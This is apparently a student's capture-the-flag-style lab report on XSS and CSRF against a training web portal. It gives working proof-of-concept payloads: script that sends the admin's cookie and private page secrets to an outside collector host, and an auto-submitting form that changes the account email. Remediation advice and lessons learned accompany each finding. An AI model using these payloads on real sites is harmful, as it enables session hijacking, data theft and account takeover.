# Web App Security Report: Northwind Community Portal (XSS & CSRF)

| | |
|---|---|
| **Engagement** | Lab 17 — Cross-Site Scripting & Cross-Site Request Forgery |
| **Target** | Northwind Community Portal (`http://web` / `http://localhost:8091`) |
| **Method** | Black-box client-side testing — crafted payloads delivered to a logged-in admin victim (headless Chromium) |
| **Access** | None — unauthenticated attacker; the admin reviews reported links |
| **Tester** | Mahmod Aldahol |
| **Date** | 2026-12-06 |
| **Overall risk** | **High** — three XSS variants (session + data theft) and a CSRF that takes over the account |

> Lab exercise. This is the client-side half of web security — attacks that run in the *victim's browser*, not
> on the server (the opposite of the server-side injection I did in Lab 06). I proved every finding against a
> real admin bot that was actually logged in, so the impact is real, not theoretical.

## 1. Executive summary
I attacked the portal as an outside user with no account. The site trusts user input in four different places,
and all four let me act as the admin without ever knowing their password. I found **reflected, stored, and DOM
XSS** — three different ways to run my JavaScript in the admin's session — and a **CSRF** bug that let me change
the admin's account email just by getting their browser to visit my page. Using the XSS I stole the admin's
session cookie and read a secret only they could see; using the CSRF I took over their account settings. The
root causes are simple and classic: input is never encoded on output, a sensitive cookie is readable by
JavaScript, and a state-changing request has no anti-CSRF token. Fixes are all standard (§4).

## 2. Findings at a glance
| # | Finding | Technique | Severity |
|---|---------|-----------|----------|
| F-1 | Reflected XSS (`/search?q=`) → session-cookie theft | reflected XSS | **High** |
| F-2 | Stored XSS (`/comments` → admin dashboard) → secret exfiltration | stored XSS | **High** |
| F-3 | DOM-based XSS (`/welcome#…` → `innerHTML`) → client-side secret theft | DOM XSS | **High** |
| F-4 | CSRF on `/profile/email` → admin account takeover | CSRF | **High** |
| F-5 | Sensitive `auth` cookie without `HttpOnly`; session cookie not `SameSite=Strict` | misconfig | Medium |

## 3. Detailed findings

### F-1 — Reflected XSS · High
**Description.** `/search` drops the `q` parameter straight into the HTML response with no encoding, so my
script executes in whoever opens the link.
**PoC.** I reported this URL and the admin bot opened it logged in:
`http://web/search?q=<script>new Image().src=`http://collector/?c=${document.cookie}`</script>`.
The admin's `auth` cookie landed on my collector: `?c=auth=FLAG{xss_reflected_…}`.
**Impact.** **Session hijacking** — with the stolen token I can impersonate the admin. Also phishing and
actions-as-the-victim via a crafted link.
**Remediation.** Context-aware output encoding (HTML-escape reflected values); a **Content-Security-Policy** as
defense in depth.

### F-2 — Stored XSS · High
**Description.** `/comments` saves my comment unescaped, and it renders again on the admin **Dashboard**, which
holds a hidden `#secret`. Stored XSS is worse than reflected — it fires against **everyone** who views the page,
with no link to click.
**PoC.** I posted the comment
`<script>new Image().src='http://collector/?s='.concat(document.getElementById('secret').innerText)</script>`.
When the admin viewed their dashboard it exfiltrated `?s=FLAG{xss_stored_…}` — data only they could see.
**Impact.** Runs arbitrary JS in every victim's session: read their private data, act as them, pivot deeper.
**Remediation.** Output-encode stored content on display; CSP; validate/sanitise on input as a second layer.

### F-3 — DOM-based XSS · High
**Description.** `/welcome` runs `document.getElementById('out').innerHTML = decodeURIComponent(location.hash…)`.
The payload lives in the `#fragment`, which **never reaches the server** — the bug is entirely in the client JS.
**PoC.** `<script>` set via `innerHTML` doesn't run, so I used an image error handler. I pre-encoded the spaces
and quotes (`%20`/`%22`/`%27`) so the payload survived the shell and the browser decoded it back:
`http://web/welcome#<img%20src=x%20onerror=%22new%20Image().src=%27http://collector/?d=%27+window.DOM_SECRET%22>`.
It exfiltrated `?d=FLAG{domxss_…}`.
**Impact.** Same as other XSS (runs in the victim's session), but invisible to any server-side filter or WAF
because the payload stays client-side.
**Remediation.** Don't write untrusted data to `innerHTML`; use `textContent`, or sanitise with a trusted
library; adopt Trusted Types + CSP.

### F-4 — CSRF → account takeover · High
**Description.** `/profile/email` changes the account email on a plain **GET with no anti-CSRF token**, and the
session cookie isn't `SameSite=Strict`, so the browser attaches it to a cross-site request.
**PoC.** I hosted an auto-submitting form on my collector and reported it:
`<form action="http://web/profile/email" method="GET"><input name=email value="pwned@evil.com"></form><script>f.submit()</script>`.
When the admin opened it, their browser submitted it *as them* and the email changed to `pwned@evil.com` — the
app then showed `FLAG{csrf_…}` as proof.
**Impact.** **Account takeover** — change the recovery email, then reset the password. No XSS and no password
needed; the server couldn't tell my forged request from a real one.
**Remediation.** Anti-CSRF (synchronizer) token on every state-changing request; `SameSite=Strict` (or `Lax`)
on the session cookie; never change state on a **GET** — use POST.

### F-5 — Insecure cookie attributes · Medium
**Description.** The sensitive `auth` token cookie is set **without `HttpOnly`**, so JavaScript can read it; the
session cookie is not `SameSite=Strict`.
**PoC.** `document.cookie` in F-1 returned `auth=FLAG{…}` — proof it's readable by script. The cross-site cookie
in F-4 is proof `SameSite` isn't locking it down.
**Impact.** `HttpOnly`-less cookie turns any XSS (F-1/F-2/F-3) into a session hijack; missing `SameSite` enables
the CSRF (F-4). This is the glue that makes the other bugs worse.
**Remediation.** `Set-Cookie: auth=…; HttpOnly; Secure; SameSite=Strict`.

## 4. Remediation summary (priority order)
| Priority | Action | Finding |
|----------|--------|---------|
| 1 | Context-aware **output encoding** on every reflected/stored value | F-1, F-2 |
| 2 | **Anti-CSRF tokens** + `SameSite=Strict`; state changes via POST only | F-4 |
| 3 | `HttpOnly` + `Secure` + `SameSite` on all cookies | F-5 |
| 4 | Stop writing untrusted data to `innerHTML` (use `textContent` / sanitiser / Trusted Types) | F-3 |
| 5 | **Content-Security-Policy** across the app — one control that blunts all three XSS | F-1, F-2, F-3 |

## 5. Lessons learned
- **All three XSS are the same root cause, different delivery.** Reflected (server echoes the URL), stored
  (server saves and replays it), DOM (client JS sinks it) — but the fix is always: encode on output, don't trust
  input, add CSP.
- **Bugs chain.** XSS alone is bad; XSS + a cookie without `HttpOnly` is a session hijack. CSRF alone is bad;
  CSRF + a state-changing GET + no `SameSite` is account takeover. I reported the chains, not just the parts.
- **Encoding/transit gotchas are real.** My DOM payload failed twice — a `+` in a GET query became a space, and
  an unquoted `onerror` with `'` broke HTML parsing — until I pre-encoded it (`%20`/`%22`/`%27`). That same
  trick is how attackers smuggle payloads past naive filters, which is exactly why **blocklists don't work and
  output encoding does.**
- **CSRF needs no code execution.** It just abuses the browser automatically attaching the session cookie. The
  server has to prove *intent* with a secret token — it can't tell a forged request from a real one otherwise.

> **YOUR NOTES:** In your own words, explain the difference between reflected, stored, and DOM XSS to an
> interviewer — and why a **Content-Security-Policy** helps with all three. (Ties F-1/F-2/F-3 together; maps to
> OWASP **A03:2021 Injection** / CWE-79, with CSRF as CWE-352.)
